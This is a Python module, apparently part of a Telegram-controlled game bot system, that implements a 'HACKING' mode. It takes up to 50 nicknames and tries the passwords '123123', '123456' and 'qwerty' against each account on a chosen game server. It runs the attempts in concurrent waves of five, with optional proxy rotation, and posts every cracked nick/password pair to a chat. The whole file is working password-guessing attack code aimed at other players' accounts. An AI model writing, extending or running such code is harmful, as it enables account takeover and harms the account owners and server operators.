"""HACKING mode: try common passwords on chosen nicks in waves of five.

The module contains input parsing and the async runner; Telegram/engine-specific
callables are injected by ``main.py`` so the logic can be tested offline.
"""

import asyncio
import logging
import re
import time

# Passwords are tried strictly in this order for every nickname.
HACKING_PASSWORDS = ("123123", "123456", "qwerty")
HACKING_WAVE_SIZE = 5
HACKING_MAX_NICKS = 50
HACKING_NICK_MAX_LEN = 32
HACKING_ATTEMPT_TIMEOUT_SEC = 65.0
HACKING_POLL_SEC = 0.25
HACKING_SUBMITTED_CONFIRM_SEC = 4.0

HACKING_NICK_RE = re.compile(r"[A-Za-z0-9_]{3,32}")
_LIST_PREFIX_RE = re.compile(r"^\s*(?:[-*•]|\d+[.)])\s*")
_SEPARATORS_RE = re.compile(r"[\s,;]+")

# A login attempt cannot succeed once the client reports any of these states.
TERMINAL_STATES = frozenset({
    "timeout", "closed", "error", "registration_required", "nickname_taken",
    "connection_failed", "disconnected", "stopped", "handshake_timeout",
    "connection_rejected", "transport_error", "server_timeout",
    "auth_password_rejected", "client_update_required",
})


def parse_hacking_nicks(value, limit=HACKING_MAX_NICKS):
    """Parse up to ``limit`` unique nicknames from one message.

    Accepts one nick per line, numbered/bulleted lines, commas, semicolons or
    spaces. Returns ``(nicks, error)``; ``error`` is None on success.
    """
    tokens = []
    for raw_line in str(value or "").splitlines():
        line = _LIST_PREFIX_RE.sub("", raw_line.strip())
        if not line:
            continue
        tokens.extend(token for token in _SEPARATORS_RE.split(line) if token)

    nicks, seen = [], set()
    for index, token in enumerate(tokens, 1):
        if (len(token) > HACKING_NICK_MAX_LEN
                or not HACKING_NICK_RE.fullmatch(token)
                or token[0] == "_" or token[-1] == "_"
                or not any(char.isalpha() for char in token)):
            return [], (f"Элемент {index}: «{token[:40]}» не похож на ник. "
                        "Допустимы латиница, цифры и «_», от 3 до 32 символов.")
        key = token.casefold()
        if key not in seen:
            seen.add(key)
            nicks.append(token)
    if not nicks:
        return [], "Список ников пуст. Отправьте nick_name, до 50 штук."
    if len(nicks) > limit:
        return [], (f"В списке {len(nicks)} ников, а за один запуск можно не больше {limit}. "
                    "Разбейте на части.")
    return nicks, None


def format_success_message(nick, password, ip, port):
    """Chat notification sent as soon as the client is confirmed in game."""
    return f"🔓 HACKING · Бот {nick} в игре! ({ip}:{port}, пароль: {password})"


def format_summary_message(ip, port, found, tested, stopped=False):
    """Final chat report after all waves (or after a stop request)."""
    header = "⏹ HACKING остановлен" if stopped else "✅ HACKING завершён"
    lines = [f"{header} · {ip}:{port}",
             f"Проверено ников: {tested}. В игре: {len(found)}."]
    if found:
        lines.append("Найденные пароли:")
        lines.extend(f"  • {nick} — {password}" for nick, password in found)
    return "\n".join(lines)


async def run_hacking(
    *, shared, chat, nicks, ip, port, publish, launch, read_state_info, stop_process,
    resolve_proxy=None, resource_ok=None,
    passwords=HACKING_PASSWORDS, wave_size=HACKING_WAVE_SIZE,
    attempt_timeout=HACKING_ATTEMPT_TIMEOUT_SEC, poll_sec=HACKING_POLL_SEC,
    submitted_confirm_sec=HACKING_SUBMITTED_CONFIRM_SEC,
    terminal_states=TERMINAL_STATES,
):
    """Try ``passwords`` for each nick, at most ``wave_size`` clients at once.

    ``launch`` is called as ``launch(ip, port, nick, "existing", password, proxy)``
    and must return ``(process, status)``; ``read_state_info(entry)`` returns the
    client state dict (``state``, ``in_world``) or a state string;
    ``stop_process(entry)`` is awaitable. A login counts as successful only on
    ``authenticated``, ``in_world``, or a stable ``submitted`` state (so a
    transient submit before «неверный пароль» is not reported as success).
    On success the nick/password is announced to ``chat`` and the client is
    stopped so the next wave gets a free slot. Returns found pairs.
    """
    log = logging.getLogger(__name__)
    nicks = list(nicks)
    total = len(nicks)
    found = []
    tested = 0
    wave_no = 0
    waves_total = (total + wave_size - 1) // wave_size if wave_size else 0

    async def try_nick(nick, slot):
        for password in passwords:
            if shared.get("stop_launch"):
                return None
            if resource_ok is not None and not resource_ok():
                shared["stop_launch"] = True
                await publish("Очередь остановлена: недостаточно свободной RAM.", force=True)
                return None
            proxy_info = {"address": None, "slot": 0, "label": "напрямую"}
            if resolve_proxy is not None:
                try:
                    resolved = await resolve_proxy()
                except Exception as exc:
                    log.warning("HACKING proxy resolution failed: %s", type(exc).__name__)
                    resolved = None
                if resolved is None:
                    shared["stop_launch"] = True
                    await publish("Очередь остановлена: нет свободного IP-слота.", force=True)
                    return None
                proxy_info = resolved

            try:
                process, status = await asyncio.to_thread(
                    launch, ip, port, nick, "existing", password, proxy_info["address"]
                )
            except Exception as exc:
                log.warning("HACKING launch failed for %s: %s", nick, type(exc).__name__)
                continue
            entry = {
                "process": process, "status": status, "nick": nick,
                "endpoint": f"{ip}:{port}", "mode": "existing", "password": password,
                "proxy": bool(proxy_info.get("address")),
                "proxy_slot": proxy_info.get("slot", 0),
                "proxy_label": proxy_info.get("label", "напрямую"),
            }
            shared.setdefault("bots", {})[slot] = entry
            shared["batch_attempted"] = max(shared.get("batch_attempted", 0), slot)
            started = time.monotonic()
            submitted_since = None
            try:
                while not shared.get("stop_launch") and process.poll() is None:
                    info = read_state_info(entry)
                    state = info.get("state", "connecting") if isinstance(info, dict) else str(info)
                    now = time.monotonic()
                    entered = state == "authenticated" or (state == "submitted" and isinstance(info, dict)
                                                           and bool(info.get("in_world")))
                    if state == "submitted":
                        if submitted_since is None:
                            submitted_since = now
                        elif now - submitted_since >= submitted_confirm_sec:
                            entered = True
                    else:
                        submitted_since = None
                        if state in terminal_states:
                            break
                    if entered:
                        try:
                            await chat.send_message(format_success_message(nick, password, ip, port))
                        except Exception as exc:
                            log.warning("HACKING success report failed: %s", type(exc).__name__)
                        return (nick, password)
                    if now - started >= attempt_timeout:
                        break
                    await asyncio.sleep(poll_sec)
            finally:
                entry["stop_requested"] = True
                try:
                    await stop_process(entry)
                except Exception as exc:
                    log.warning("HACKING client stop failed: %s", type(exc).__name__)
                shared.get("bots", {}).pop(slot, None)
        return None

    try:
        for wave_start in range(0, total, wave_size):
            if shared.get("stop_launch"):
                break
            wave = nicks[wave_start:wave_start + wave_size]
            wave_no += 1
            await publish(f"Волна {wave_no}/{waves_total}: {', '.join(wave)}", force=True)
            tasks = [asyncio.create_task(try_nick(nick, wave_start + i + 1))
                     for i, nick in enumerate(wave)]
            try:
                outcomes = await asyncio.gather(*tasks)
            finally:
                for task in tasks:
                    if not task.done():
                        task.cancel()
                await asyncio.gather(*tasks, return_exceptions=True)
            for nick, outcome in zip(wave, outcomes):
                if outcome:
                    found.append(outcome)
            tested += len(wave)
            shared["batch_pending_count"] = max(0, total - tested)
            await publish(
                f"Волна {wave_no}/{waves_total} завершена. "
                f"В игре: {len(found)}, не подошли: {tested - len(found)}.",
                force=True,
            )
    finally:
        shared["batch_pending_count"] = 0
        shared["batch_queue_settled"] = True
        try:
            await chat.send_message(
                format_summary_message(ip, port, found, tested, bool(shared.get("stop_launch")))
            )
        except Exception as exc:
            log.warning("HACKING summary report failed: %s", type(exc).__name__)
    return found
